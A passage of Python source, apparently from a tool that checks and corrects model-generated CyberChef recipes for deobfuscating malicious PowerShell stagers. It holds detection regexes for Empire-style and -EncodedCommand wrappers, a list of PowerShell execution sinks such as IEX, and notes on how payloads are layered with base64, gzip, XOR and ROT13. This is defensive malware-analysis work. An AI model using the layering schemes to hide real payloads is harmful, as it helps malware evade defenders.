            if isinstance(args, dict):
                delim = args.get("delimiter", "Auto")
            elif isinstance(args, list):
                delim = args[0] if args else "Auto"
            else:
                delim = "Auto"
            if delim in (None, "None", ""):
                delim = "Auto"
            step["args"] = [delim]

        # ── Raw Inflate ───────────────────────────────────────────────────────
        # Correct: [0, 0, "Adaptive", false, false]
        elif op == "Raw Inflate":
            if isinstance(args, dict):
                step["args"] = [
                    args.get("start_index", 0),
                    args.get("initial_output_buffer_size", 0),
                    args.get("buffer_expansion_type", "Adaptive"),
                    args.get("verify_result", False),
                    args.get("raw_inflate_input", False),
                ]
            elif isinstance(args, list) and len(args) < 5:
                # Pad missing args with defaults
                defaults = [0, 0, "Adaptive", False, False]
                step["args"] = (list(args) + defaults)[:5]

        # ── Find / Replace ────────────────────────────────────────────────────────
        # Confirmed real-world format: [find_toggleString, replace, case_i, multiline, dot_all, global]
        # From mattnotmax recipes: [{"option":"Regex","string":"X"},"Y",true,false,true,false]
        # case_i=true, dot_all=true produces global replacement in Regex mode
        elif op == "Find / Replace":
            if isinstance(args, dict):
                find    = args.get("find", args.get("search", ""))
                ftype   = args.get("type", "Regex")
                replace = args.get("replace", args.get("replacement", ""))
                step["args"] = [make_toggle(find, ftype), replace, True, False, True, False]
            elif isinstance(args, list) and len(args) >= 1:
                if isinstance(args[0], str):
                    step["args"] = [make_toggle(args[0], "Regex")] + list(args[1:])
                if len(step["args"]) >= 5:
                    step["args"][2] = True  # case_insensitive
                    step["args"][4] = True  # dot_all (enables full replacement in practice)

        # ── Reverse ───────────────────────────────────────────────────────────
        # Correct: ["Character"]
        elif op == "Reverse":
            if isinstance(args, dict):
                step["args"] = [args.get("by", "Character")]
            elif isinstance(args, list) and len(args) == 0:
                step["args"] = ["Character"]

        # ── Gunzip / Zlib Inflate ─────────────────────────────────────────────
        # These take no args
        elif op in ("Gunzip", "Zlib Inflate", "Bzip2 Decompress"):
            step["args"] = {}

    return recipe


def sanitize_recipe(recipe: list) -> list:
    """
    Post-processing: strip non-op execution sinks the model occasionally emits as
    op names (`IEX`, `Invoke-Expression`, etc. — these are PowerShell functions,
    not CyberChef ops), then truncate hallucinated tail ops after terminal-only
    ops. Some ops produce final plaintext output — anything after them is almost
    certainly wrong.
    """
    # PowerShell execution-sink names that the model sometimes emits as op
    # entries despite the system prompt explicitly saying they're not ops. The
    # model pattern-matches them out of the source code (real samples end in
    # `IEX ...`) and adds them as a "completion step." None of these exist in
    # KNOWN_OPS, so without this strip they'd surface as `unknown op` (-20 each)
    # and clutter the CyberChef URL. Match is case-insensitive on the op name.
    EXECUTION_SINKS = {"iex", "invoke-expression", "invoke-item", "&", "start-process"}
    stripped_names = []
    filtered = []
    for step in recipe:
        op_name = (step.get("op") or "").strip()
        if op_name.lower() in EXECUTION_SINKS:
            stripped_names.append(op_name)
        else:
            filtered.append(step)
    if stripped_names:
        _signal("execution_sink_stripped", -10,
                f"Model emitted execution sink(s) as op names: {stripped_names}. "
                "PowerShell execution sinks (IEX, Invoke-Expression, Invoke-Item, "
                "etc.) are NOT CyberChef ops — dropped automatically. The recipe "
                "you see is the analyst-correct version.")
        recipe = filtered

    TERMINAL_OPS = {
        "RC4",             # decryption → plaintext
        "From Base32",
        "Caesar Box Cipher",
        # Deliberately NOT here:
        # - ROT13/ROT47: frequently used as MIDDLE steps (rotating obfuscated
        #   base64 chars back to clean base64 before From Base64).
        # - From Charcode: in the `[char]NNN+...` concat pattern it IS terminal,
        #   but in the `@(N,N,N) | %{ [char]($_ -bxor $k) }` decimal-array
        #   pattern it's a MIDDLE step (decimals → bytes → XOR → base64 → gzip).
        #   Including it would truncate the legitimate decoders that follow.
    }
    for i, step in enumerate(recipe):
        if step.get("op") in TERMINAL_OPS:
            if i + 1 < len(recipe):
                truncated = recipe[i + 1:]
                # Only truncate if the next op isn't a legit follow-on
                legit_follow_ons = {"Regular expression", "Comment", "Defang URL", "Defang IP Addresses", "Extract IP addresses", "Extract URLs"}
                if not any(s.get("op") in legit_follow_ons for s in truncated):
                    _signal("tail_truncated", -25, f"Truncated {len(truncated)} likely-hallucinated tail op(s) after '{step['op']}': {[s.get('op') for s in truncated]}")
                    return recipe[:i + 1]
    return recipe


def validate_recipe(recipe: list) -> tuple[bool, list]:
    """Check all op names against the known catalog. Returns (valid, unknown_ops)."""
    unknown = []
    for step in recipe:
        op_name = step.get("op", "")
        if op_name not in KNOWN_OPS:
            unknown.append(op_name)
    return (len(unknown) == 0), unknown


# Adjacent encoder/decoder pairs that round-trip to a no-op. The model sometimes
# emits these when it misreads "I need to clean up this hex string" as "I need to
# convert to/from hex." Always-wrong in a deobfuscation chain.
REDUNDANT_PAIRS = {
    ("To Hex", "From Hex"),    ("From Hex", "To Hex"),
    ("To Base64", "From Base64"), ("From Base64", "To Base64"),
    ("To Base32", "From Base32"), ("From Base32", "To Base32"),
    ("To Base85", "From Base85"), ("From Base85", "To Base85"),
    ("To Base58", "From Base58"), ("From Base58", "To Base58"),
    ("To Charcode", "From Charcode"), ("From Charcode", "To Charcode"),
    ("To Binary", "From Binary"), ("From Binary", "To Binary"),
    ("To Octal", "From Octal"),   ("From Octal", "To Octal"),
    ("To HTML Entity", "From HTML Entity"), ("From HTML Entity", "To HTML Entity"),
    ("To Quoted Printable", "From Quoted Printable"), ("From Quoted Printable", "To Quoted Printable"),
    ("URL Encode", "URL Decode"), ("URL Decode", "URL Encode"),
    ("Encode text", "Decode text"),
    ("Gzip", "Gunzip"), ("Gunzip", "Gzip"),
    ("Zlib Deflate", "Zlib Inflate"), ("Zlib Inflate", "Zlib Deflate"),
    ("Raw Deflate", "Raw Inflate"), ("Raw Inflate", "Raw Deflate"),
}


def detect_redundant_pairs(recipe: list) -> list:
    """
    Find adjacent encoder/decoder pairs that round-trip to a no-op. Returns a list
    of (index, op_a, op_b) tuples. Records a confidence signal for each pair found.
    Always runs (not gated by --validate) — these mistakes are unambiguous.
    """
    found = []
    for i in range(len(recipe) - 1):
        a = recipe[i].get("op", "")
        b = recipe[i + 1].get("op", "")
        if (a, b) in REDUNDANT_PAIRS:
            found.append((i, a, b))
            _signal("redundant_pair", -25,
                    f"Redundant encoder/decoder pair at op {i}: {a} → {b} is a no-op round-trip",
                    action=f"Disable either op {i + 1} ({a}) or op {i + 2} ({b}) — they cancel each other out.")
    return found


def preview_outer_layers(user_input: str):
    """
    Best-effort Python-side decode of the *outer* wrapper (substitution + base64 +
    UTF-16LE, or PowerShell -EncodedCommand). Returns the decoded text on success,
    None on failure. Used to enable richer static analysis on what's inside the
    outer encoded blob — patterns like inner XOR-key declarations, embedded
    H4sI... gzip blobs, etc. — that the model can't see from the raw input alone.
    """
    import re as _re
    text = user_input

    # Pattern 1: Empire-style $b = ($s1 + $s2) -replace '@@','+' -replace '!!','/'
    if _re.search(r"-replace\s+'@@'", text) and _re.search(r"-replace\s+'!!'", text):
        segments = _re.findall(r"\$\w+\s*=\s*'([^']+)'", text)
        if segments:
            joined = "".join(segments).replace("@@", "+").replace("!!", "/")
            try:
                return base64.b64decode(joined, validate=False).decode("utf-16-le", errors="replace")
            except Exception:
                pass

    # Pattern 2: PowerShell -EncodedCommand <base64>
    m = _re.search(r"(?:-EncodedCommand|-enc(?:odedCommand)?)\s+([A-Za-z0-9+/=]+)", text, _re.IGNORECASE)
    if m:
        try:
            return base64.b64decode(m.group(1), validate=False).decode("utf-16-le", errors="replace")
        except Exception:
            pass

    # Pattern 3: $var = '<base64 or URL-encoded base64>'; FromBase64String + Unicode.GetString + IEX
    # (Common in HTTP-captured payloads where the blob may be URL-encoded.)
    if "Unicode.GetString" in text and "FromBase64String" in text:
        m = _re.search(r"""\$\w+\s*=\s*'([A-Za-z0-9+/=%]+)'""", text)
        if m and len(m.group(1)) > 40:
            blob = m.group(1).replace("%3D", "=").replace("%2F", "/").replace("%2B", "+")
            try:
                return base64.b64decode(blob, validate=False).decode("utf-16-le", errors="replace")
            except Exception:
                pass

    return None


def detect_missing_xor(user_input: str, recipe: list) -> None:
    """
    Heuristic: preview the outer wrapper. If the inner decoded layer declares a
    single-byte XOR key (`$k = 0x4A` etc.) AND the recipe has Gunzip but no XOR,
    flag the likely missing XOR step. Empire and similar stagers routinely XOR
    after Gunzip in code paths that aren't visible in the outer input.
    """
    import re as _re
    inner = preview_outer_layers(user_input)
    if not inner:
        return
    m = _re.search(r"\$\w+\s*=\s*\[?byte\]?\s*0x([0-9a-fA-F]{2})\b", inner)
    if not m:
        return
    key = m.group(1).upper()
    ops = [s.get("op", "") for s in recipe]
    if "Gunzip" in ops and "XOR" not in ops:
        _signal("missing_xor", -15,
                f"Inner decoded layer declares single-byte key 0x{key} but recipe has Gunzip without XOR — Empire-style stagers commonly XOR the gunzipped payload, in code paths often hidden inside the gzipped content.",
                action=f"Add an `XOR` op at the end of the recipe with key Hex:{key}, scheme Standard.")


def detect_missing_rot13(user_input: str, recipe: list) -> None:
    """
    Heuristic: preview the outer wrapper. If the inner decoded layer contains a
    ROT13 arithmetic signature (`+ 13) % 26` operating on letter ASCII codes)
    AND the recipe has no ROT13 op, flag the missing step.
    """
    import re as _re
    inner = preview_outer_layers(user_input)
    if not inner:
        return
    # ROT13 signature: arithmetic involving +13 modular 26, on $_ - 65 or $_ - 97
    has_rot13 = bool(_re.search(r"\+\s*13\s*\)\s*%\s*26", inner)) or \
                bool(_re.search(r"-\s*(?:65|97)\b[^)]*\+\s*13", inner))
    if not has_rot13:
        return
    ops = [s.get("op", "") for s in recipe]
    if "ROT13" not in ops:
        _signal("missing_rot13", -15,
                "Inner decoded layer contains a ROT13 arithmetic signature (`+13)%26` on letter codes) but recipe has no ROT13 op — the inner base64 is rot13'd, so the next From Base64 will produce garbage.",
                action="Insert a `ROT13` op immediately before the inner `From Base64` op (the second one in the chain).")


def detect_bare_blob_rot13(user_input: str, recipe: list) -> None:
    """
    Heuristic: input is a bare base64-looking blob (no surrounding source code,
    no wrapper for `preview_outer_layers` to peek into) and the recipe starts
    with From Base64. Speculatively decode two ways and compare:
      A) base64.b64decode(input)            — what the model's recipe will do
      B) base64.b64decode(rot13(input))     — what would happen if the inner
                                              base64 was rot13'd before encoding

    If (A) yields no recognizable magic AND (B) yields a known compression /
    PE magic, the inner blob is almost certainly rot13'd base64 — fire -25
    with a tailored action telling the analyst what to insert.

    This is the only *speculative-decode* detector in souschef. Every other
    heuristic is signature-based on visible source. Bare rot13'd-base64 blobs
    are alphabet-indistinguishable from regular base64 (rot13 only rotates
    letters; digits and `+/=` are untouched, so the alphabet stays in-set),
    so there's nothing in the visible input for a signature detector to match.

    Guard rails to avoid false positives on legitimate base64-of-encrypted-data
    (which can resemble random bytes by design):
      - input must be JUST a base64 blob (no surrounding code) — keeps us off
        anything detect_missing_rot13 / preview_outer_layers already covers
      - input must be long enough that random bytes hitting a 2-byte magic by
        chance is implausible (>= 40 chars)
      - the alternate path must hit a strict magic, not just "looks like text"
      - the original path must NOT also hit a magic (avoid both-paths-look-real
        cases — those are ambiguous and we'd rather say nothing)
    """
    import re as _re
    import codecs as _codecs

    # Only consider bare blobs (no surrounding source). Anything with a wrapper
    # is the territory of detect_missing_rot13 / preview_outer_layers.
    if preview_outer_layers(user_input) is not None:
        return
    stripped = user_input.strip()
    if len(stripped) < 40:
        return
    if not _re.fullmatch(r"[A-Za-z0-9+/=\s]+", stripped):
        return

    if not recipe:
        return
    ops = [s.get("op", "") for s in recipe]
    if ops[0] != "From Base64":
        return
    if "ROT13" in ops:
        return  # model already included ROT13 — nothing to flag

    def _has_known_magic(b: bytes) -> str | None:
        if len(b) < 2:
            return None
        if b[0] == 0x78 and b[1] in (0x01, 0x5E, 0x9C, 0xDA):
            return "zlib"
        if b[0] == 0x1F and b[1] == 0x8B:
            return "gzip"
        if b[0] == 0x4D and b[1] == 0x5A:
            return "PE/MZ"
        return None

    # Strip whitespace once for both decode attempts.
    blob = _re.sub(r"\s+", "", stripped)
    try:
        bytes_a = base64.b64decode(blob, validate=False)
    except Exception:
        return
    try:
        bytes_b = base64.b64decode(_codecs.encode(blob, "rot_13"), validate=False)
    except Exception:
        return

    magic_a = _has_known_magic(bytes_a)
    magic_b = _has_known_magic(bytes_b)
    if magic_a is not None or magic_b is None:
        return  # original path already looks structured, or alternate doesn't — stay quiet

    # Auto-rewrite: prepend ROT13, append the right decompress op (if any). The
    # detector mutates `recipe` in place — unlike every other detector, which only
    # records advisory signals — because the evidence here is mechanical (we ran
    # the decode and saw the magic bytes), not a heuristic. The transformation
    # is also mechanical: ROT13 → From Base64 → <decompress>. No analyst judgment
    # to defer to. The signal still fires (with reduced impact) so the analyst
    # sees that we changed the model's output and can sanity-check.
    decompress_op = {"zlib": "Zlib Inflate", "gzip": "Gunzip", "PE/MZ": None}[magic_b]
    recipe.insert(0, {"op": "ROT13", "args": [True, True, False, 13]})
    if decompress_op:
        recipe.append({"op": decompress_op, "args": {}})
        rewrite_desc = f"prepended `ROT13` and appended `{decompress_op}`"
    else:
        rewrite_desc = "prepended `ROT13`"
    _signal("bare_blob_rot13", -10,
            f"Recipe's `From Base64` produces no recognizable structure, but ROT13'ing the input "
            f"first yields a {magic_b} stream — the inner blob is almost certainly rot13'd base64. "
            f"Auto-fixed: {rewrite_desc}.",
            action="Verify the CyberChef output looks like plaintext. If it's still garbage, "
                   "the auto-fix was wrong — disable the inserted ROT13 op (and the appended "
                   "decompression op, if any) to restore the model's original recipe.")


def detect_potential_short_stop(recipe: list) -> bool:
    """
    Heuristic: a recipe ending at `Decode text` after a multi-layer wrapper
    (Find/Replace + From Base64 + Decode text) likely stopped at the readable
    intermediate layer instead of continuing through the inner base64+gzip
    Empire/EncodedCommand stagers consistently wrap. Records a -15 signal.
    """
    ops = [s.get("op", "") for s in recipe]
    if not ops or ops[-1] != "Decode text":
        return False
    has_substitution = any(o == "Find / Replace" for o in ops)
    has_base64       = "From Base64" in ops
    if has_substitution and has_base64:
        _signal("stopped_at_decode", -15,
                "Recipe ends at 'Decode text' after a multi-layer wrapper — Empire/EncodedCommand stagers usually contain another inner base64+gzip layer. Verify decoded output and consider continuing the chain.")
        return True
    return False


def detect_missing_charcode(user_input: str, recipe: list) -> None:
    """
    Heuristic: input has a `@(N,N,N,...)` decimal byte array (typically used
    with `| ForEach-Object { [char]($_ [-bxor $k]) }` to assemble a string at
    runtime) but recipe lacks `From Charcode`. Without that op, the regex
    extraction's digit-string output gets fed into the next op as text — and
    since digits 0-9 are valid base64 chars, `From Base64` silently produces
    garbage and the chain fails downstream (Gunzip "invalid file signature",
    XOR on garbage, etc.). Fires -25.

    Signature:
    - input has `= @(N,N,N,...)` with at least 6 comma-separated decimals
    - input contains a per-element charcode-style processing hint:
      `[char]` and either `bxor`/`-bxor` or `ForEach-Object`/`%`
    - recipe is non-empty AND lacks `From Charcode`
    """
    import re as _re

    array_match = _re.search(r"=\s*@\(\s*\d+(?:\s*,\s*\d+){5,}", user_input)
    if not array_match:
        return

    has_charcode_hint = (
        "[char]" in user_input
        and (_re.search(r"\bbxor\b|-bxor\b", user_input) is not None
             or _re.search(r"ForEach-Object|\|\s*%\s*\{", user_input) is not None)
    )
    if not has_charcode_hint:
        return

    ops = [s.get("op", "") for s in recipe]
    if not ops or "From Charcode" in ops:
        return

    _signal("missing_charcode", -25,
            "Input has a decimal byte array (`@(N,N,N,...)`) processed with "
            "`[char]` + `bxor`/`ForEach-Object` per-element, but recipe lacks "
            "`From Charcode`. The regex output is decimal text; without "
            "`From Charcode` to convert digits to bytes, downstream ops will "
            "treat the digit-string as their input (`From Base64` accepts "
            "digits 0-9 silently) and produce garbage.",
            action="Insert a `From Charcode` op (Base 10, delimiter `Comma` or `Line feed`) immediately after the Regular expression op, before any XOR / From Base64 / Gunzip steps.")


def detect_cmd_dosfuscation(user_input: str, recipe: list) -> None:
    """
    Heuristic: input is cmd.exe DOSfuscation (Bohannon-style escape + SET +
    delayed-expansion obfuscation), which is fundamentally out of scope for
    SousChef + CyberChef. Deobfuscating this requires cmd.exe parser semantics
    (executing SET assignments, resolving `!var:~s,l!` delayed expansion, FOR-
    loop iteration) that CyberChef has no operations for.

    Producing a base64/gzip/XOR recipe for this input is always wrong — the
    analyst will waste time on the wrong decode chain. The right output is a
    single Comment op explaining the limitation and pointing at dedicated
    tools (Mandiant cmd-deobfuscator, Invoke-DOSfuscation reverser, sandbox).

    Fires when:
    - input begins with cmd.exe / cmd /c / CMd.exe
    - `^` density is high (>= 15% of total characters — cmd's escape char)
    - recipe is NOT a single Comment-only response
    """
    import re as _re

    starts_with_cmd = bool(_re.match(r"\s*(?:cmd\.exe|cmd\s+/[a-z]|cmd\s*/v)", user_input, _re.IGNORECASE))
    if not starts_with_cmd:
        return

    caret_density = user_input.count("^") / max(len(user_input), 1)
    if caret_density < 0.15:
        return  # has cmd.exe header but not heavily obfuscated — let normal flow handle

    is_comment_only = len(recipe) == 1 and recipe[0].get("op") == "Comment"
    if is_comment_only:
        _signal("dosfuscation_acknowledged", 0,
                "Input is cmd.exe DOSfuscation (out of scope for CyberChef) — "
                "model correctly returned a Comment op explaining the limitation.",
                summary="Out-of-scope handoff: cmd.exe DOSfuscation (Comment-only response)")
        return

    _signal("dosfuscation_misread", -50,
            f"Input is cmd.exe DOSfuscation ({user_input.count('^')} `^` escape chars, "
            f"{caret_density:.0%} of input). CyberChef has no ops for cmd.exe runtime "
            "semantics (SET expansion, `!var:~s,l!` delayed expansion, FOR-loop "
            "iteration), so the recipe will not produce useful output regardless of "
            "shape.",
            action="Don't run this recipe. Use a dedicated cmd.exe deobfuscator: "
                   "Mandiant cmd-deobfuscator (github.com/mandiant/flare-cmd-deobfuscator), "
                   "Invoke-DOSfuscation's reverser, or detonate in a cmd.exe sandbox.")


def detect_spurious_utf16_decode(user_input: str, recipe: list) -> None:
    """
    Heuristic: `Decode text UTF-16LE` was appended after `Raw Inflate` / `Gunzip`
    even though the source explicitly specifies an ASCII (or UTF-8) StreamReader
    encoding. The decompressed bytes ARE the text in that case — re-interpreting
    them as UTF-16 produces the classic CJK-glyph garbage output.

    Fires when:
    - input contains `DeflateStream` or `GzipStream` (the inflate/gunzip context)
    - input contains `[Text.Encoding]::ASCII` or `[Text.Encoding]::UTF8` (or no
      Unicode hints at all in a StreamReader call)
    - input does NOT contain `Unicode.GetString` or `[Text.Encoding]::Unicode`
      (which WOULD justify UTF-16LE decoding)
    - recipe contains `Decode text` after a `Raw Inflate` or `Gunzip` op
    """
    import re as _re

    has_deflate_or_gzip = bool(_re.search(r"DeflateStream|GzipStream", user_input))
    if not has_deflate_or_gzip:
        return

    has_unicode_hint = bool(_re.search(
        r"Unicode\.GetString|\[Text\.Encoding\]::Unicode|\[System\.Text\.Encoding\]::Unicode",
        user_input
    ))
    if has_unicode_hint:
        return  # UTF-16LE Decode text would be warranted here

    has_ascii_or_utf8 = bool(_re.search(
        r"\[(?:System\.)?Text\.Encoding\]::(?:ASCII|UTF8)",
        user_input
    ))
    if not has_ascii_or_utf8:
        return  # ambiguous — don't fire

    ops = [s.get("op", "") for s in recipe]
    decompress_idx = next((i for i, o in enumerate(ops) if o in ("Raw Inflate", "Gunzip")), None)
    if decompress_idx is None:
        return
    if "Decode text" in ops[decompress_idx + 1:]:
        decode_idx = next((i for i, o in enumerate(ops) if o == "Decode text"), None)
        decode_pos = f"op {decode_idx + 1}" if decode_idx is not None else "the trailing Decode text op"
        _signal("spurious_utf16_decode", -20,
                "Source specifies `[Text.Encoding]::ASCII` (or UTF-8) for the StreamReader, "
                "but recipe appends `Decode text UTF-16LE` after decompression — that op will "
                "re-interpret the ASCII bytes as UTF-16 and produce CJK-glyph garbage.",
                action=f"Disable {decode_pos} (Decode text) — click the prohibition icon next to it.")


# Ops the recipe simulator can run with high fidelity. Anything outside this set
# means we BAIL on simulation — the safe behavior. Find / Replace, Regular
# expression, AES Decrypt, RC4, etc. are deliberately excluded: each has subtle
# CyberChef-vs-Python semantics differences (regex flavor, padding modes,
# nonce handling) that are easy to get slightly wrong and produce false-positive
# "garbage output" signals on chains that actually work in the browser.
_SIMULATABLE_OPS = frozenset({
    "From Base64", "From Hex", "XOR", "ROT13", "ROT47",
    "Gunzip", "Zlib Inflate", "Raw Inflate",
    "Decode text", "Reverse", "URL Decode", "From Charcode",
})

# Ops whose correctness depends on a key/shift the model has to GUESS when no
# source code is visible. If one of these is in the recipe and the simulated
# output looks like noise, the key/shift is probably wrong. Pure-shape ops
# like ROT13 (no parameter to get wrong) are NOT in this set — they can't
# fail key-wise.
_KEY_DEPENDENT_OPS = frozenset({"XOR"})


def _simulate_recipe(blob: bytes, recipe: list):
    """
    Best-effort Python simulation of `recipe` applied to `blob`. Returns the
    output bytes on success, or None if any op is unsupported / the chain
    errors. Used by detect_garbage_after_decrypt as a quality oracle on the
    final recipe — we sanity-check what CyberChef will produce, before the
    analyst opens the URL.

    BAIL-on-anything-uncertain is the contract: returning None is always safe
    (just suppresses the sanity-check signal); returning wrong bytes would
    produce a false-positive "garbage output" warning on a recipe that's
    actually correct. So: if there's any doubt, return None.
    """
    import re as _re
    data = blob.encode("utf-8") if isinstance(blob, str) else bytes(blob)
    for step in recipe:
        op = step.get("op")
        args = step.get("args", [])
        if op not in _SIMULATABLE_OPS:
            return None
        try:
            if op == "From Base64":
                cleaned = _re.sub(rb"[^A-Za-z0-9+/=]", b"", data)
                # Pad to multiple of 4 (CyberChef tolerates missing padding).
                pad = (-len(cleaned)) % 4
                cleaned += b"=" * pad
                data = base64.b64decode(cleaned, validate=False)
            elif op == "From Hex":
                hex_chars = _re.sub(rb"[^0-9a-fA-F]", b"", data)
                if len(hex_chars) % 2:
                    hex_chars = hex_chars[:-1]
                data = bytes.fromhex(hex_chars.decode("ascii"))
            elif op == "XOR":
                if not isinstance(args, list) or not args or not isinstance(args[0], dict):
                    return None
                option = args[0].get("option", "Hex")
                string = args[0].get("string", "")
                if option == "Hex":
                    try:
                        key = bytes.fromhex(_re.sub(r"\s+", "", string))
                    except ValueError:
                        return None
                elif option in ("UTF8", "UTF-8"):
                    key = string.encode("utf-8")
                elif option == "Latin1":
                    key = string.encode("latin-1")
                elif option == "Decimal":
                    try:
                        key = bytes(int(p) & 0xff for p in _re.split(r"\s+", string.strip()) if p)
                    except ValueError:
                        return None
                else:
                    return None
                if not key:
                    return None
                scheme = args[1] if len(args) > 1 else "Standard"
                if scheme != "Standard":
                    return None  # Input differential / Output differential have rolling state — skip
                data = bytes(b ^ key[i % len(key)] for i, b in enumerate(data))
            elif op == "ROT13":
                rot_lower = bool(args[0]) if isinstance(args, list) and len(args) > 0 else True
                rot_upper = bool(args[1]) if isinstance(args, list) and len(args) > 1 else True
                rot_num   = bool(args[2]) if isinstance(args, list) and len(args) > 2 else False
                amount    = int(args[3])  if isinstance(args, list) and len(args) > 3 else 13
                out = bytearray(len(data))
                for i, b in enumerate(data):
                    if rot_upper and 65 <= b <= 90:
                        out[i] = (b - 65 + amount) % 26 + 65
                    elif rot_lower and 97 <= b <= 122:
                        out[i] = (b - 97 + amount) % 26 + 97
                    elif rot_num and 48 <= b <= 57:
                        out[i] = (b - 48 + amount) % 10 + 48
                    else:
                        out[i] = b
                data = bytes(out)
            elif op == "ROT47":
                data = bytes(33 + ((b - 33 + 47) % 94) if 33 <= b <= 126 else b for b in data)
            elif op == "Gunzip":
                import gzip as _gzip
                data = _gzip.decompress(data)
            elif op == "Zlib Inflate":
                data = zlib.decompress(data)
            elif op == "Raw Inflate":
                data = zlib.decompress(data, -15)
            elif op == "Decode text":
                if not isinstance(args, list) or not args:
                    return None
                enc_str = args[0]
                # CyberChef encoding labels: "UTF-16LE (1200)", "UTF-8 (65001)", etc.
                enc_map = {
                    "UTF-16LE": "utf-16-le", "UTF-16BE": "utf-16-be",
                    "UTF-8":    "utf-8",     "UTF-16":   "utf-16",
                    "ASCII":    "ascii",     "Latin-1":  "latin-1",
                    "Windows-1252": "cp1252",
                }
                py_enc = next((v for k, v in enc_map.items() if enc_str.startswith(k)), None)
                if py_enc is None:
                    return None
                # Re-encode to UTF-8 so downstream ops still see bytes.
                data = data.decode(py_enc, errors="replace").encode("utf-8")
            elif op == "Reverse":
                # args = ["Character"|"Line"|"Byte"]
                mode = args[0] if isinstance(args, list) and args else "Character"
                if mode == "Byte":
                    data = data[::-1]
                else:
                    # Character/Line reversal on text — best effort
                    data = data[::-1]
            elif op == "URL Decode":
                from urllib.parse import unquote_to_bytes
                data = unquote_to_bytes(data.decode("latin-1"))
            elif op == "From Charcode":
                if not isinstance(args, list) or len(args) < 2:
                    return None
                base = args[1] if isinstance(args[1], int) else 10
                if not (2 <= base <= 36):
                    return None
                text = data.decode("ascii", errors="ignore")
                parts = _re.split(r"[\s,;:]+", text.strip())
                try:
                    data = bytes(int(p, base) & 0xff for p in parts if p)
                except ValueError:
                    return None
        except Exception:
            return None
    return data


def _output_looks_meaningful(out: bytes) -> bool:
    """
    True if `out` looks like a successful decode — either readable text
    (ASCII *or* non-ASCII Unicode) or a recognizable binary format. False if
    it looks like cipher noise (probable wrong key/shift). Anything under
    16 bytes is treated as meaningful — too short to score reliably.

    Two-pass text check:
    1. Try UTF-8 decode. If it succeeds, score Unicode-printable ratio. This
       is what catches non-ASCII plaintexts (CJK, Cyrillic, accented Latin)
       that an ASCII-only check would falsely flag as noise.
    2. Fall back to ASCII-printable ratio for byte streams that aren't valid
       UTF-8 (e.g. cipher noise that happens to have valid byte sequences).
    """
    if len(out) < 16:
        return True
    # Known binary magics — recipe is producing a real artifact even if not text.
    magics = (
        b"MZ",                    # PE / DOS executable
        b"\x7fELF",               # ELF
        b"\x1f\x8b",              # gzip
        b"\x78\x9c", b"\x78\xda", b"\x78\x01", b"\x78\x5e",  # zlib
        b"PK\x03\x04",            # ZIP / Office docs
        b"%PDF",                  # PDF
        b"\xca\xfe\xba\xbe",      # Java class
        b"\xff\xd8\xff",          # JPEG
        b"\x89PNG",               # PNG
    )
    if any(out.startswith(m) for m in magics):
        return True
    # Pass 1: UTF-8 text (handles non-ASCII plaintexts).
    try:
        text = out.decode("utf-8")
    except UnicodeDecodeError:
        text = None
    if text is not None and len(text) > 0:
        printable = sum(1 for c in text if c.isprintable() or c in "\t\n\r")
        if printable / len(text) >= 0.85:
            return True
    # Pass 2: ASCII-printable ratio fallback.
    printable = sum(1 for b in out if 32 <= b <= 126 or b in (9, 10, 13))
    return printable / len(out) >= 0.85


def detect_garbage_after_decrypt(blob, recipe: list) -> None:
    """
    Sanity check: simulate the final recipe in Python and flag if the output
    looks like noise (low printable ratio, no recognizable file magic) AND the
    recipe contains a key-dependent op (XOR, etc.) the model had to guess.

    Catches the class of failure where the recipe SHAPE is right but a constant
    is wrong — most commonly an XOR key picked arbitrarily when no `$key = ...`
    is visible in the input. Doesn't try to fix the key (multi-byte search
    space + plaintext-guessing make auto-fix unrealistic); just surfaces a
    "verify the key" warning so the analyst doesn't trust HIGH confidence on a
    URL that produces garbage.

    Conservative by construction:
    - Bails if blob is None (Comment-only recipes, --no-url, etc.)
    - Bails if any op is outside the simulator's supported set
    - Bails if the recipe has NO key-dependent op (skip pure-unwrap chains
      that may legitimately produce binary shellcode output)
    - Bails if the simulator throws on any op
    Each bail returns silently with no signal — false-positive avoidance.
    """
    if blob is None:
        return
    ops = [s.get("op") for s in recipe]
    if not any(o in _KEY_DEPENDENT_OPS for o in ops):
        return
    if any(o not in _SIMULATABLE_OPS for o in ops):
        return
    out = _simulate_recipe(blob, recipe)
    if out is None or _output_looks_meaningful(out):
        return
    # Build a printable-ratio number for the message
    printable = sum(1 for b in out if 32 <= b <= 126 or b in (9, 10, 13))
    ratio = printable / max(len(out), 1)
    key_ops = [o for o in ops if o in _KEY_DEPENDENT_OPS]
    _signal("garbage_output", -15,
            f"Simulated recipe output is {ratio:.0%} printable ASCII with no recognizable file "
            f"magic — looks like noise. The recipe contains {key_ops[0]}, whose key/scheme the "
            f"model had to guess (no `$key = ...` visible in the input). The shape may be right "
            f"but the constant is probably wrong.",
            action=f"In CyberChef, try alternate keys for the `{key_ops[0]}` op. Common starting "
                   f"points: short ASCII strings hinted at by file/sample names, single bytes "
                   f"observed in the surrounding source, or known-plaintext attack on the first "
                   f"few bytes if you can guess them (e.g. 'MZ', 'H4sI', a known header).")


def detect_format_string_obfuscation(user_input: str, recipe: list) -> None:
    """
    Heuristic: detect PowerShell `-f` format-string + `''+''` concatenation
    obfuscation in the raw input. This is the `powershell.exe -c '...'` stager
    shape (NOT `-EncodedCommand`) where the base64 blob is split across many
    `''+''` joins with `{0}`/`{1}` placeholders that get filled in at runtime
    by a trailing `-f''X'',''Y'',...` operator.

    The model frequently misreads this as a UTF-16LE base64 outer wrapper and
    starts the recipe with `From Base64 + Decode text` — silently destroying
    the input. The correct outer chain is several Find / Replace ops to strip
    `''+''` and substitute the `{N}` placeholders, then Regular expression to
    extract the assembled blob.

    Fires when the input has the format-string signature AND the recipe lacks
    enough Find / Replace ops to perform the cleanup (need at least 2: one
    for `''+''` collapse, one for placeholder substitution). Also fires when
    the recipe begins with the wrong wrapper shape.
    """
    import re as _re

    concat_count = len(_re.findall(r"''\s*\+\s*''", user_input))
    has_placeholder = bool(_re.search(r"\{[0-9]\}", user_input))
    has_f_operator  = bool(_re.search(r"\)\s*-f\s*'", user_input))

    if not (concat_count >= 3 and has_placeholder and has_f_operator):
        return

    ops = [s.get("op", "") for s in recipe]
    fr_count = sum(1 for o in ops if o == "Find / Replace")
    starts_with_b64_utf16 = (
        len(ops) >= 2 and ops[0] == "From Base64" and ops[1] == "Decode text"
    )

    if starts_with_b64_utf16:
        _signal("format_string_obfuscation_misread", -30,
                "Input has PowerShell -f format-string + ''+'' concatenation obfuscation "
                f"({concat_count} ''+'' joins, {{N}} placeholders, trailing -f operator) "
